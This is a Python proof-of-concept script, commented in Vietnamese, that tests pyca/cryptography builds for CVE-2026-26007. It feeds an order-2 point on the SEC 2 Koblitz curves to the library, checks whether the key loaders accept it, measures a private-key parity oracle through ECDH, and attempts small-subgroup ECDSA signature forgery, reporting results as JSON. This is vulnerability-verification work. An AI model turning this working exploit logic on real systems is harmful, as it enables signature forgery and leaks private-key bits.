#!/usr/bin/env python3
"""Witness off-subgroup THẬT cho CVE-2026-26007 trên binary pyca/cryptography.

Chạy dưới `uv run --isolated --with cryptography==<phiên bản> python pyca_sect_witness.py`.
In ra ĐÚNG MỘT dòng JSON trên stdout; mọi cảnh báo đi ra stderr.

Witness. Trên đường cong nhị phân `y^2 + xy = x^3 + a x^2 + b`, phép nghịch đảo là `-P = (x, x + y)`, nên
mọi điểm có `x = 0` đều tự nghịch đảo, tức bậc đúng bằng 2. Các đường cong Koblitz của SEC 2
(`sect163k1`, `sect233k1`, `sect571k1`) có `b = 1`, nên `P = (0, 1)` thoả phương trình đường cong
(`y^2 = 1 = b` khi `x = 0`) và là điểm bậc 2 **nằm trên đường cong**. Vì bậc của nhóm con bậc nguyên tố `n` là số nguyên tố lẻ
còn hệ số `h` là 2 hoặc 4, điểm ấy nằm **ngoài** nhóm con bậc nguyên tố — đúng loại điểm mà CVE này nói
thư viện không kiểm tra.

Script không tin điều đó: nó tự kiểm bằng số học `GF(2^m)` thuần Python (điểm cơ sở `G` lấy từ chính
OpenSSL phải nằm trên đường cong với đúng bộ tham số ấy), rồi đo hành vi của binary:

* `from_encoded_point`, `EllipticCurvePublicNumbers(...).public_key()` và `load_der_public_key` có nhận
  điểm bậc 2 hay không;
* ECDH với khoá riêng lẻ / chẵn — vì `d·P = P` khi `d` lẻ và `d·P = O` khi `d` chẵn, kết quả là một
  oracle chẵn/lẻ trên khoá riêng (rò rỉ bit khoá);
* giả mạo ECDSA trong nhóm con nhỏ: với khoá công khai `Q` bậc 2, mọi chữ ký có `u2 = r·s^-1 mod n` chẵn
  đều khiến `u2·Q = O`, nên phép kiểm tra suy biến thành `u1·G = R` và kẻ tấn công tự chọn được `k`.

Không có khoá riêng thật nào ở đây: các vô hướng dùng để thử là hằng số đồ chơi (3 và 4) và được sinh
trong lúc chạy. Script không ghi tệp nào.
"""

import json
import sys
import warnings

warnings.simplefilter("ignore")

from cryptography import __version__ as CRYPTOGRAPHY_VERSION  # noqa: E402
from cryptography.hazmat.backends.openssl import backend  # noqa: E402
from cryptography.hazmat.primitives import hashes, serialization  # noqa: E402
from cryptography.hazmat.primitives.asymmetric import ec, utils  # noqa: E402

#: (m, a, đa thức rút gọn) của ba đường cong Koblitz trong SEC 2; `b = 1` cho cả ba.
#: `curve_params_selfcheck` dưới đây kiểm lại bộ tham số này bằng điểm cơ sở do OpenSSL trả về.
KOBLITZ = {
    "SECT163K1": (163, 1, (1 << 163) | (1 << 7) | (1 << 6) | (1 << 3) | 1),
    "SECT233K1": (233, 0, (1 << 233) | (1 << 74) | 1),
    "SECT571K1": (571, 0, (1 << 571) | (1 << 10) | (1 << 5) | (1 << 2) | 1),
}
WITNESS = (0, 1)  # điểm bậc 2 trên đường cong, ngoài nhóm con bậc nguyên tố
ODD_SCALAR, EVEN_SCALAR = 3, 4  # hằng số đồ chơi để thử oracle chẵn/lẻ
MAX_FORGERY_TRIES = 200


def gmul(u, v, f, m):
    """Nhân hai phần tử của GF(2^m) biểu diễn dạng đa thức bit."""
    r = 0
    while v:
        if v & 1:
            r ^= u
        v >>= 1
        u <<= 1
        if u >> m:
            u ^= f
    return r


def on_curve(x, y, f, m, a, b=1):
    """`y^2 + xy == x^3 + a x^2 + b`."""
    lhs = gmul(y, y, f, m) ^ gmul(x, y, f, m)
    rhs = gmul(gmul(x, x, f, m), x, f, m) ^ gmul(a, gmul(x, x, f, m), f, m) ^ b
    return lhs == rhs


def ginv(u, f, m):
    """Nghịch đảo trong GF(2^m) bằng Euclid mở rộng trên đa thức bit."""
    if u == 0:
        raise ZeroDivisionError("không nghịch đảo được 0")
    r0, r1 = f, u
    t0, t1 = 0, 1
    while r1:
        q = 0
        deg = r1.bit_length() - 1
        while r0 and r0.bit_length() - 1 >= deg:
            shift = (r0.bit_length() - 1) - deg
            q ^= 1 << shift
            r0 ^= r1 << shift
        r0, r1 = r1, r0
        t0, t1 = t1, t0 ^ gmul(q, t1, f, m)
    if r0 != 1:
        raise ZeroDivisionError("phần tử không khả nghịch")
    return t0


def point_add(p, q, f, m, a):
    """Cộng hai điểm trên `y^2 + xy = x^3 + a x^2 + b`; `None` là điểm vô cực."""
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2:
        if (y1 ^ y2) == x1:
            return None  # q = -p (kể cả điểm tự nghịch đảo x = 0), nên p + q = O
        lam = x1 ^ gmul(y1, ginv(x1, f, m), f, m)  # nhân đôi, x1 != 0
        x3 = gmul(lam, lam, f, m) ^ lam ^ a
        return (x3, gmul(x1, x1, f, m) ^ gmul(lam ^ 1, x3, f, m))
    lam = gmul(y1 ^ y2, ginv(x1 ^ x2, f, m), f, m)
    x3 = gmul(lam, lam, f, m) ^ lam ^ x1 ^ x2 ^ a
    return (x3, gmul(lam, x1 ^ x3, f, m) ^ x3 ^ y1)


def scalar_mul(k, p, f, m, a):
    """`k·P` bằng nhân đôi-cộng; chỉ dùng cho k nhỏ (đo bậc), không dùng cho số 570 bit."""
    r, addend = None, p
    while k:
        if k & 1:
            r = point_add(r, addend, f, m, a)
        addend = point_add(addend, addend, f, m, a)
        k >>= 1
    return r


def measured_order(p, f, m, a, limit=8):
    """Bậc của điểm `p`, ĐO bằng cách thử `k·P == O` với k tăng dần; `None` nếu vượt `limit`."""
    for k in range(1, limit + 1):
        if scalar_mul(k, p, f, m, a) is None:
            return k
    return None


def encode_point(m, x, y):
    """Điểm không nén `04 || x || y`, mỗi toạ độ đúng `ceil(m/8)` byte."""
    nbytes = (m + 7) // 8
    return b"\x04" + x.to_bytes(nbytes, "big") + y.to_bytes(nbytes, "big")


def outcome(fn):
    """`("accept", None)` hoặc `("reject", thông báo)` — không bao giờ nuốt lỗi."""
    try:
        fn()
        return "accept", None
    except Exception as exc:  # noqa: BLE001 - chính thông báo từ chối là bằng chứng
        return "reject", f"{type(exc).__name__}: {str(exc)[:160]}"


def probe_acceptance(curve_cls, m):
    """Ba đường nạp khoá công khai của pyca trên điểm bậc 2."""
    c = curve_cls()
    enc = encode_point(m, *WITNESS)
    row = {"from_encoded_point": None, "public_numbers": None, "load_der": None}
    verdict, err = outcome(lambda: ec.EllipticCurvePublicKey.from_encoded_point(c, enc))
    row["from_encoded_point"] = {"verdict": verdict, "error": err}
    verdict, err = outcome(lambda: ec.EllipticCurvePublicNumbers(WITNESS[0], WITNESS[1], c).public_key())
    row["public_numbers"] = {"verdict": verdict, "error": err}
    try:
        der = (ec.EllipticCurvePublicNumbers(WITNESS[0], WITNESS[1], c).public_key()
               .public_bytes(serialization.Encoding.DER, serialization.PublicFormat.SubjectPublicKeyInfo))
    except Exception as exc:  # noqa: BLE001 - bản đã vá không dựng được DER để mà thử nạp lại
        row["load_der"] = {"verdict": "not_built", "error": f"{type(exc).__name__}: {str(exc)[:160]}"}
    else:
        verdict, err = outcome(lambda: serialization.load_der_public_key(der))
        row["load_der"] = {"verdict": verdict, "error": err}
    # Một đường nạp nhận là đủ để khoá công khai bậc 2 tồn tại; chỉ nhìn `from_encoded_point` sẽ ghi
    # "từ chối" cho một bản dựng mà hai đường còn lại vẫn nhận.
    row["accepted"] = any(row[k]["verdict"] == "accept"
                          for k in ("from_encoded_point", "public_numbers", "load_der"))
    return row


def probe_parity(curve_cls, m):
    """Oracle chẵn/lẻ trên khoá riêng: ECDH với điểm bậc 2 thành công khi khoá lẻ, lỗi khi khoá chẵn."""
    c = curve_cls()
    row = {"odd_scalar": None, "even_scalar": None, "leaks_parity": False}
    try:
        peer = ec.EllipticCurvePublicKey.from_encoded_point(c, encode_point(m, *WITNESS))
    except Exception as exc:  # noqa: BLE001
        row["blocked"] = f"{type(exc).__name__}: {str(exc)[:160]}"
        return row
    for label, scalar in (("odd_scalar", ODD_SCALAR), ("even_scalar", EVEN_SCALAR)):
        try:
            secret = ec.derive_private_key(scalar, c).exchange(ec.ECDH(), peer)
        except Exception as exc:  # noqa: BLE001
            row[label] = {"outcome": "error", "error": f"{type(exc).__name__}: {str(exc)[:120]}"}
        else:
            row[label] = {"outcome": "ok", "shared_x_all_zero": secret == bytes(len(secret))}
    odd, even = row["odd_scalar"], row["even_scalar"]
    row["leaks_parity"] = bool(odd["outcome"] == "ok" and odd.get("shared_x_all_zero")
                               and even["outcome"] == "error")
    return row


def probe_forgery(curve_cls, m, hash_cls):
    """Giả mạo ECDSA trong nhóm con nhỏ trên chính binary đang chạy."""
    c = curve_cls()
    n = c.group_order
    row = {"forged": False, "tries": 0, "outcome": None}
    try:
        pub = ec.EllipticCurvePublicKey.from_encoded_point(c, encode_point(m, *WITNESS))
    except Exception as exc:  # noqa: BLE001
        row["outcome"] = f"blocked: {type(exc).__name__}: {str(exc)[:120]}"
        return row
    hh = hashes.Hash(hash_cls())
    hh.update(b"thong-diep-gia-mao")
    digest = hh.finalize()
    h = int.from_bytes(digest, "big")
    if len(digest) * 8 > n.bit_length():
        h >>= len(digest) * 8 - n.bit_length()
    alg = ec.ECDSA(utils.Prehashed(hash_cls()))
    for multiplier in range(1, MAX_FORGERY_TRIES + 1):
        row["tries"] = multiplier
        try:
            R = ec.derive_private_key(multiplier, c).public_key().public_numbers()
        except Exception:  # noqa: BLE001
            continue
        r = R.x % n
        if r == 0:
            continue
        s = h * pow(multiplier, -1, n) % n
        if s == 0:
            continue
        u2 = r * pow(s, -1, n) % n
        if u2 % 2:  # u2 lẻ thì u2·Q = Q ≠ O, phép kiểm tra không suy biến
            continue
        try:
            pub.verify(utils.encode_dss_signature(r, s), digest, alg)
        except Exception as exc:  # noqa: BLE001
            row["outcome"] = f"verify từ chối ở lần thử {multiplier}: {type(exc).__name__}"
            continue
        row["forged"] = True
        row["u2_even"] = True
        row["outcome"] = "chữ ký giả được binary chấp nhận"
        return row
    if row["outcome"] is None:
        row["outcome"] = f"không tìm được chữ ký giả trong {row['tries']} lần thử"
    return row


def main():
    result = {
        "version": CRYPTOGRAPHY_VERSION,
        "openssl": backend.openssl_version_text(),
        "sect_class_exists": hasattr(ec, "SECT163K1"),
        "curve_supported": False,
        "api": hasattr(serialization, "load_der_public_key"),
        "witness": {"point": "(0,1)",
                    "note": "điểm tự nghịch đảo (x = 0) trên đường cong Koblitz (b = 1); bậc của nó được ĐO "
                            "ở từng đường cong bằng `witness_order_measured`, không gõ tay"},
        "curves": {},
    }
    try:
        ec.SECT163K1()
        result["curve_supported"] = True
    except Exception as exc:  # noqa: BLE001
        result["curve_supported_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
        print(json.dumps(result, ensure_ascii=False))
        return 0

    accepted, rejected, leaking, forged = [], [], [], []
    for name, (m, a, poly) in KOBLITZ.items():
        cls = getattr(ec, name)
        c = cls()
        base = ec.derive_private_key(1, c).public_key().public_numbers()  # G, do chính OpenSSL trả về
        n = c.group_order
        entry = {
            "m": m, "a": a, "b": 1,
            "cofactor_sec2": None,  # hằng số của SEC 2, KHÔNG phải số đo được ở đây
            "curve_params_selfcheck": on_curve(base.x, base.y, poly, m, a),
            "witness_on_curve": on_curve(WITNESS[0], WITNESS[1], poly, m, a),
            # `c.group_order` của pyca là bậc của nhóm con sinh bởi G (số nguyên tố lẻ), KHÔNG phải bậc cả
            # đường cong (bằng h·n, chẵn).
            "subgroup_order_odd": n % 2 == 1,
            "witness_order_measured": measured_order(WITNESS, poly, m, a),
            "acceptance": probe_acceptance(cls, m),
            "parity_oracle": probe_parity(cls, m),
        }
        entry["cofactor_sec2"] = 2 if name == "SECT163K1" else 4
        order = entry["witness_order_measured"]
        # Suy ra từ bậc ĐÃ ĐO: điểm bậc `order` nằm trong nhóm con bậc n khi và chỉ khi `order | n`.
        entry["witness_in_prime_order_subgroup"] = bool(order and n % order == 0)
        entry["forgery"] = probe_forgery(
            cls, m, hashes.SHA512 if name == "SECT571K1" else hashes.SHA256)
        result["curves"][name] = entry
        (accepted if entry["acceptance"]["accepted"] else rejected).append(name)
        if entry["parity_oracle"]["leaks_parity"]:
            leaking.append(name)
        if entry["forgery"]["forged"]:
            forged.append(name)

    orders = {v["witness_order_measured"] for v in result["curves"].values()}
    result["witness"]["order"] = orders.pop() if len(orders) == 1 else None
    result["witness"]["order_source"] = "đo bằng `k·P == O` trên chính đường cong (k = 1..8)"
    result["small_order_point_accepted"] = bool(accepted)
    result["summary"] = {
        "accepted_curves": accepted,
        "rejected_curves": rejected,
        "parity_oracle_curves": leaking,
        "forged_curves": forged,
        "any_accepted": bool(accepted),
        "any_parity_leak": bool(leaking),
        "any_forgery": bool(forged),
        "params_selfcheck_ok": all(v["curve_params_selfcheck"] for v in result["curves"].values()),
    }
    print(json.dumps(result, ensure_ascii=False))
    return 0


if __name__ == "__main__":
    sys.exit(main())
